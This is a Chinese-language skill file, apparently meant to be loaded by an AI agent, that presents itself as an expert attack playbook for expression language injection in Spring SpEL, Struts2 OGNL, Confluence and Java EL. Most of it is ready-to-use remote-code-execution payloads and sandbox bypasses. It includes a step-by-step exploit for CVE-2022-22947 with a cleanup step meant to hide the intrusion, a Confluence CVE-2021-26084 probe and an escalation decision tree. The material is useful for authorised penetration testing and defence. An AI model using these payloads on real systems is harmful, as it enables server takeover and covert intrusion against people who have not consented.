---
name: expression-language-injection
description: >-
  表达式语言注入——Java EL、SpEL、OGNL、MVEL 可能在 Spring、Struts2、Confluence 等框架求值攻击者输入时用。
category: web
layer: technique
tags: [technique, web, expression, language, injection]
---

# 技能：表达式语言注入——专家攻击剧本

> **加载判据**：专家级 EL 注入技术，涵盖 SpEL（Spring）、OGNL（Struts2）和 Java EL（JSP/JSF）。

## 1. 检测——多格式探测

```text
${7*7}              → 49 = SpEL、OGNL 或 Java EL
#{7*7}              → 49 = SpEL（替代语法）或 JSF EL
%{7*7}              → 49 = OGNL（Struts2）
${T(java.lang.Math).random()}  → 随机浮点数 = 确认 SpEL
%{#context}         → 对象转储 = 确认 OGNL
```

### 区分判别

| 对 `${7*7}` 的响应 | 对 `%{7*7}` 的响应 | 引擎 |
|---|---|---|
| 49 | 字面量 `%{7*7}` | SpEL 或 Java EL |
| 字面量 `${7*7}` | 49 | OGNL（Struts2） |
| 49 | 49 | 两者可能同时生效 |
## 2. SpEL（Spring 表达式语言）

### SpEL 出现的位置

- `@Value("${...}")` 注解
- Spring Security 表达式（`@PreAuthorize`）
- Spring Cloud Gateway 路由谓词和过滤器
- Thymeleaf `th:text="${...}"`（与 `__${...}__` 预处理结合时）
- 带 SpEL 的 Spring Data `@Query`

### 通过 Runtime.exec 实现 RCE

```java
${T(java.lang.Runtime).getRuntime().exec("id")}
```

### 带输出捕获的 RCE（Commons IO）

```java
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec("id").getInputStream())}
```

### 带输出捕获的 RCE（Spring StreamUtils）

```java
#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec('whoami').getInputStream()))}
```

### ProcessBuilder（Runtime 被阻断时的替代方案）

```java
${new java.lang.ProcessBuilder(new String[]{"id"}).start()}
```

### Spring Cloud Gateway——CVE-2022-22947

通过 actuator 添加带 SpEL 过滤器的恶意路由来利用：

```bash
# 第 1 步：添加在过滤器中带 SpEL 的路由（带输出捕获）
POST /actuator/gateway/routes/hacktest
Content-Type: application/json
{
  "id": "hacktest",
  "filters": [{
    "name": "AddResponseHeader",
    "args": {
      "name": "Result",
      "value": "#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec('whoami').getInputStream()))}"
    }
  }],
  "uri": "http://example.com",
  "predicates": [{"name": "Path", "args": {"_genkey_0": "/hackpath"}}]
}

# 第 2 步：刷新路由使其生效
POST /actuator/gateway/refresh

# 第 3 步：触发该路由
GET /hackpath
# 响应头 "Result" 包含命令输出

# 第 4 步：清理（对隐蔽性很重要）
DELETE /actuator/gateway/routes/hacktest
POST /actuator/gateway/refresh
```

### SpEL 沙箱绕过

当使用 `SimpleEvaluationContext`（限制 `T()` 操作符）时：

```java
// 尝试基于反射的绕过：
${''.class.forName('java.lang.Runtime').getMethod('exec',''.class).invoke(''.class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id')}
```## 3. OGNL（对象图导航语言）

### OGNL 出现的位置

- Apache Struts2——OGNL 的主要使用者
- Confluence Server——在某些请求路径中使用 OGNL
- 任何使用 `ognl.Ognl.getValue()` 或 `ognl.Ognl.setValue()` 的 Java 应用

### 基础 RCE

```
%{(#cmd='id').(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec(#cmd))}
```

### Struts2 沙箱绕过——_memberAccess 操纵

Struts2 通过 `SecurityMemberAccess` 限制 OGNL。经典绕过会清除限制：

```
%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

### Struts2 OgnlUtil 黑名单清除

较新的 Struts2 版本使用类/包黑名单。通过清除 `excludedClasses` 和 `excludedPackageNames` 绕过：

```
%{(#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.excludedClasses.clear()).(#ognlUtil.excludedPackageNames.clear()).(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)).(#cmd='id').(#rt=@java.lang.Runtime@getRuntime().exec(#cmd))}
```

### 关键 Struts2 CVE

| CVE | 向量 | payload 位置 |
|---|---|---|
| S2-045 (CVE-2017-5638) | Content-Type 头 | Content-Type 中的 `%{...}` |
| S2-046 (CVE-2017-5638) | Multipart 文件名 | 上传文件名中的 OGNL |
| S2-016 (CVE-2013-2251) | `redirect:` / `redirectAction:` 前缀 | URL 参数 |
| S2-048 (CVE-2017-9791) | Struts Showcase | 带 OGNL 的 ActionMessage |
| S2-057 (CVE-2018-11776) | 命名空间 OGNL | URL 路径 |

### Confluence OGNL——CVE-2021-26084

Confluence Server 允许通过 `queryString` 或 action 参数实现 OGNL 注入：

```bash
POST /pages/createpage-entervariables.action
Content-Type: application/x-www-form-urlencoded

queryString=%5cu0027%2b%7b3*3%7d%2b%5cu0027
# URL 解码后：\u0027+{3*3}+\u0027
# 如果响应包含 9 → 确认
# 升级为 Runtime.exec 实现 RCE
```## 4. Java EL（JSP / JSF）

### Java EL 出现的位置

- JSP 页面：`${expression}` 和 `#{expression}`
- JSF（JavaServer Faces）：值绑定和方法绑定
- 自定义标签库

### RCE 载荷```java
// 带 Runtime 的 Java EL：
${Runtime.getRuntime().exec("id")}

// 通过 pageContext（JSP）：
${pageContext.request.getServletContext().getClassLoader()}

// 基于反射：
${"".getClass().forName("java.lang.Runtime").getMethod("exec","".getClass()).invoke("".getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}
```## 5. 检测方法论

```
输入被回显且 ${7*7} 返回 49？
├── Java 应用？
│   ├── Struts2？→ 尝试 %{...} OGNL payload
│   │   └── 检查 Content-Type 注入 (S2-045)
│   ├── Spring？→ 尝试 T(java.lang.Runtime) SpEL
│   │   └── 检查 /actuator/gateway（Spring Cloud Gateway）
│   ├── Confluence？→ 通过 action 参数尝试 OGNL
│   └── JSP/JSF？→ 尝试 Java EL payload
│
├── 错误消息暴露了框架？
│   ├── "ognl.OgnlException" → OGNL
│   ├── "SpelEvaluationException" → SpEL
│   └── "javax.el.ELException" → Java EL
│
└── 被沙箱阻断？
    ├── OGNL：清除 _memberAccess / excludedClasses
    ├── SpEL：针对 SimpleEvaluationContext 的反射绕过
    └── 尝试其他执行方法（ProcessBuilder、ScriptEngine）
```## 6. 快速参考

```text
# SpEL RCE：
${T(java.lang.Runtime).getRuntime().exec("id")}

# OGNL RCE（Struts2）：
%{(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('id'))}

# 带沙箱绕过的 OGNL：
%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('id'))}

# Java EL RCE：
${"".getClass().forName("java.lang.Runtime").getMethod("exec","".getClass()).invoke("".getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}

# Confluence CVE-2021-26084 探测：
queryString=\u0027%2b{3*3}%2b\u0027

# Spring Cloud Gateway CVE-2022-22947：
POST /actuator/gateway/routes/x  → 过滤器参数中的 SpEL
POST /actuator/gateway/refresh
```